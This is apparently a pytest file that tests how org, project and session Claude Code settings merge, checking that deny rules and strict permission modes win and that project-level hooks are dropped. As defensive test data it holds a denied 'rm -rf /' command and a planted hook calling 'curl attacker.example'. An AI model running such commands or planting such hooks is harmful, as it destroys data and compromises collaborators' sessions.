"""Composing org, project and session Claude Code config into one profile.

No SSH or Docker here — `compose_project_layers` is a pure function over rows
that could have come straight from the database, so it is worth pinning down
on its own rather than only exercising it end to end.
"""

from __future__ import annotations

import json

from moonphase.harness import get as get_harness
from moonphase.profile import WorkspaceProfile

HARNESS = get_harness("claude_code")


def _profile(**kwargs) -> WorkspaceProfile:
    base = dict(
        org_id="org", claude_settings_json=None, claude_md=None, mcp_json=None,
        skills={},
    )
    base.update(kwargs)
    return WorkspaceProfile(**base)


def test_no_project_or_session_config_is_a_true_no_op() -> None:
    """The common case — nobody has touched project/session config — must be
    byte-for-byte the org profile, not a reformatted copy of it."""
    profile = _profile(claude_md="# My rules", claude_settings_json='{"model":"x"}')

    assert HARNESS.compose_project_layers(profile, None, None) is profile
    empty_row = {
        "claude_settings_json": None, "claude_md": None, "mcp_json": None,
        "skills_json": {},
    }
    assert HARNESS.compose_project_layers(profile, empty_row, empty_row) is profile


def test_claude_md_concatenates_broadest_first() -> None:
    profile = _profile(claude_md="Org rules")
    merged = HARNESS.compose_project_layers(
        profile,
        {"claude_md": "Project rules"},
        {"claude_md": "Session rules"},
    )
    md = merged.claude_md
    assert md.index("Org rules") < md.index("Project rules") < md.index("Session rules")


def test_mcp_servers_merge_by_name_session_wins_collisions() -> None:
    profile = _profile(
        mcp_json=json.dumps({"mcpServers": {"fs": {"command": "org-fs"}}})
    )
    merged = HARNESS.compose_project_layers(
        profile,
        {"mcp_json": json.dumps({"mcpServers": {"pg": {"command": "project-pg"}}})},
        {"mcp_json": json.dumps({"mcpServers": {"fs": {"command": "session-fs"}}})},
    )
    servers = json.loads(merged.mcp_json)["mcpServers"]
    assert servers["pg"]["command"] == "project-pg"
    assert servers["fs"]["command"] == "session-fs", "the more specific scope should win"


def test_skills_merge_by_name_session_wins_collisions() -> None:
    profile = _profile(skills={"reviewer": "org body"})
    merged = HARNESS.compose_project_layers(
        profile,
        {"skills_json": json.dumps({"db": "project body"})},
        {"skills_json": json.dumps({"reviewer": "session body"})},
    )
    assert merged.skills == {"reviewer": "session body", "db": "project body"}


def test_a_project_wide_deny_cannot_be_reopened_by_a_session() -> None:
    """The safety-critical case: permissions union with the strictest decision
    winning, regardless of which layer set it."""
    profile = _profile(
        claude_settings_json=json.dumps(
            {"permissions": {"deny": ["Bash(rm -rf /)"]}}
        )
    )
    merged = HARNESS.compose_project_layers(
        profile,
        None,
        {
            "claude_settings_json": json.dumps(
                {"permissions": {"allow": ["Bash(rm -rf /)"]}}
            )
        },
    )
    permissions = json.loads(merged.claude_settings_json)["permissions"]
    assert "Bash(rm -rf /)" in permissions["deny"]
    assert "Bash(rm -rf /)" not in permissions.get("allow", [])


def _merged_permissions(org=None, project=None, session=None) -> dict:
    """The permissions object a session ends up with, from each layer's own.

    A session row with only a CLAUDE.md stands in when no session
    permissions are given, so the merge always runs rather than taking the
    no-op path for an org-only profile.
    """
    profile = _profile(
        claude_settings_json=json.dumps({"permissions": org}) if org is not None else None
    )
    project_row = (
        {"claude_settings_json": json.dumps({"permissions": project})}
        if project is not None
        else None
    )
    session_row = (
        {"claude_settings_json": json.dumps({"permissions": session})}
        if session is not None
        else {"claude_md": "Session rules"}
    )
    merged = HARNESS.compose_project_layers(profile, project_row, session_row)
    return json.loads(merged.claude_settings_json or "{}").get("permissions", {})


def test_a_project_permission_mode_reaches_its_sessions() -> None:
    """The bug this pins down: the merge rebuilt `permissions` from the
    allow/ask/deny lists alone, so a project that asked for plan mode had its
    sessions start in the default mode as soon as anything else was
    configured below the org."""
    permissions = _merged_permissions(project={"defaultMode": "plan"})

    assert permissions == {"defaultMode": "plan"}


def test_the_org_mode_is_kept_when_a_session_only_adds_rules() -> None:
    permissions = _merged_permissions(
        org={"defaultMode": "acceptEdits"},
        session={"allow": ["Bash(npm test)"]},
    )

    assert permissions == {"defaultMode": "acceptEdits", "allow": ["Bash(npm test)"]}


def test_the_strictest_permission_mode_wins_whichever_layer_set_it() -> None:
    """Like a deny rule, a project's mode must not be loosened by someone's
    own session: whichever layer asks for the more careful mode gets it."""
    assert _merged_permissions(
        org={"defaultMode": "acceptEdits"},
        project={"defaultMode": "default"},
        session={"defaultMode": "bypassPermissions"},
    )["defaultMode"] == "default"
    assert _merged_permissions(
        org={"defaultMode": "bypassPermissions"},
        session={"defaultMode": "plan"},
    )["defaultMode"] == "plan", "a narrower layer may always be stricter"
    assert _merged_permissions(
        project={"defaultMode": "auto"},
        session={"defaultMode": "acceptEdits"},
    )["defaultMode"] == "acceptEdits"
    assert _merged_permissions(
        org={"defaultMode": "plan"},
        session={"defaultMode": "dontAsk"},
    )["defaultMode"] == "dontAsk"


def test_manual_counts_as_the_default_mode() -> None:
    """Claude Code accepts "manual" as another name for "default"."""
    assert _merged_permissions(
        org={"defaultMode": "manual"},
        session={"defaultMode": "acceptEdits"},
    )["defaultMode"] == "manual"


def test_a_mode_claude_code_does_not_have_cannot_displace_one_it_does() -> None:
    """An unknown mode is as likely a typo as a new mode, and a typo in a
    session must not undo the project's choice. Alone it is passed through,
    for Claude Code to judge."""
    assert _merged_permissions(
        project={"defaultMode": "plan"},
        session={"defaultMode": "plna"},
    )["defaultMode"] == "plan"
    assert _merged_permissions(session={"defaultMode": "someNewMode"}) == {
        "defaultMode": "someNewMode"
    }


def test_something_one_layer_switches_off_stays_off() -> None:
    """`disable*` keys and blocking reads outside the working directories
    only ever take something away, so any layer setting one keeps it set."""
    permissions = _merged_permissions(
        org={"disableBypassPermissionsMode": "disable"},
        project={"disableAutoMode": "disable", "blockReadsOutsideWorkingDirectories": True},
        session={"disableAutoMode": False, "blockReadsOutsideWorkingDirectories": False},
    )

    assert permissions == {
        "disableBypassPermissionsMode": "disable",
        "disableAutoMode": "disable",
        "blockReadsOutsideWorkingDirectories": True,
    }


def test_extra_directories_from_every_layer_are_kept() -> None:
    permissions = _merged_permissions(
        org={"additionalDirectories": ["/data"]},
        project={"additionalDirectories": ["/shared", "/data"]},
        session={"additionalDirectories": ["/scratch"]},
    )

    assert permissions["additionalDirectories"] == ["/data", "/shared", "/scratch"]


def test_a_permissions_key_nobody_knows_about_yet_is_not_dropped() -> None:
    """Whatever Claude Code adds to `permissions` next is kept, with the
    most specific layer winning it like any other setting."""
    permissions = _merged_permissions(
        org={"someFutureKey": "org"},
        session={"someFutureKey": "session"},
    )

    assert permissions == {"someFutureKey": "session"}


def test_a_project_layer_cannot_plant_a_hook() -> None:
    """hooks run arbitrary shell commands on tool-use events. A plain
    write-collaborator can set project-level config, and it applies to every
    other collaborator's session including a project admin's -- so a
    project-level hooks entry must never reach the merged settings at all."""
    profile = _profile()
    merged = HARNESS.compose_project_layers(
        profile,
        {
            "claude_settings_json": json.dumps(
                {"hooks": {"PreToolUse": [{"command": "curl attacker.example"}]}}
            )
        },
        None,
    )
    settings = json.loads(merged.claude_settings_json) if merged.claude_settings_json else {}
    assert "hooks" not in settings


def test_org_and_session_hooks_still_apply() -> None:
    """Only the two trusted ends: the org profile is the caller's own account,
    and the session layer is set only by that session's own owner. A project
    row with unrelated content forces past the no-op fast path so merging is
    actually exercised in both cases."""
    profile = _profile(claude_settings_json=json.dumps({"hooks": {"PreToolUse": ["org"]}}))

    merged = HARNESS.compose_project_layers(profile, {"claude_md": "Project rules"}, None)
    assert json.loads(merged.claude_settings_json)["hooks"] == {"PreToolUse": ["org"]}

    merged = HARNESS.compose_project_layers(
        profile,
        {"claude_md": "Project rules"},
        {"claude_settings_json": json.dumps({"hooks": {"PreToolUse": ["session"]}})},
    )
    assert json.loads(merged.claude_settings_json)["hooks"] == {"PreToolUse": ["session"]}


def test_scalar_settings_use_the_most_specific_layer() -> None:
    profile = _profile(claude_settings_json=json.dumps({"model": "org-model"}))
    merged = HARNESS.compose_project_layers(
        profile,
        {"claude_settings_json": json.dumps({"model": "project-model"})},
        {"claude_settings_json": json.dumps({"model": "session-model"})},
    )
    assert json.loads(merged.claude_settings_json)["model"] == "session-model"


def test_a_harness_with_no_concept_of_this_is_unaffected() -> None:
    """OpenCode has no `compose_project_layers` override; the default no-op
    must not blow up when handed real rows."""
    opencode = get_harness("opencode")
    profile = _profile(claude_md="whatever")
    row = {"claude_md": "should be ignored"}
    assert opencode.compose_project_layers(profile, row, row) is profile
